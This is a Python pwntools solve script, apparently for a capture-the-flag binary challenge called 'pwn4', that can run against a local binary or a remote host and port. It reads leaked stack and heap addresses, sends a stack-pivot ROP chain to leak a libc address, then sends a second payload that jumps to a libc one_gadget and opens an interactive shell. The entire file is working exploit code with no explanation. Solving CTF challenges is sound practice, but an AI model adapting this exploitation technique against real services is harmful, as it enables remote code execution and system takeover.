from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn4_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6")
_arch = 32
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

def _log(_str, _data):
    print(f"{_str}: {hex(_data)}")

chall = conn()

def check():
    chall.interactive()
    exit()

def main():
    chall.recvuntil(b'stack address leak: ')
    _stack = int(chall.recvline()[:-1], 16) - 0x1c
    chall.recvuntil(b'heap address leak: ')
    _heap = int(chall.recvline()[:-1], 16)
    _pop_ebp = 0x8049503
    _pop_ebx = 0x8049022
    _log("Stack", _stack)
    _log("Heap", _heap)
    payload = flat({0: p(exe.sym['main']),
                    0x4 * 5: p(_heap + 0x500) + p(_stack - 4) + p(_heap + 0x500),
                    0x4f0: p(_heap + 0x508) + p(0x804c01c + 0x1da8) + p(0) + p(_pop_ebp) + p(_heap + 0x600) + p(exe.sym['main'] + 183),
                    0x600 - 8 - 0x14: p(_heap + 0x600 - 0x30)})
    chall.sendlineafter(b'get shell!', payload)
    chall.recvline()

    libc.address = int.from_bytes(chall.recvuntil(b'\x90')[:-1], 'little') - 0x6dc40
    print(hex(libc.address))
    _pop_eax = libc.address + 0x000283e2
    _one_gadget = libc.address + 0x144adb

    payload = flat({0x1c: p(_heap + 0x500) + p(_heap + 0x700 + 4 - 0xf8)})
    payload += p(0) * 3
    payload += p(_pop_eax) + p(0) + p(_pop_ebp) + p(libc.address + 0x1eb000) + p(_one_gadget)
    chall.sendline(payload)
    check()

if __name__ == "__main__":
    main()
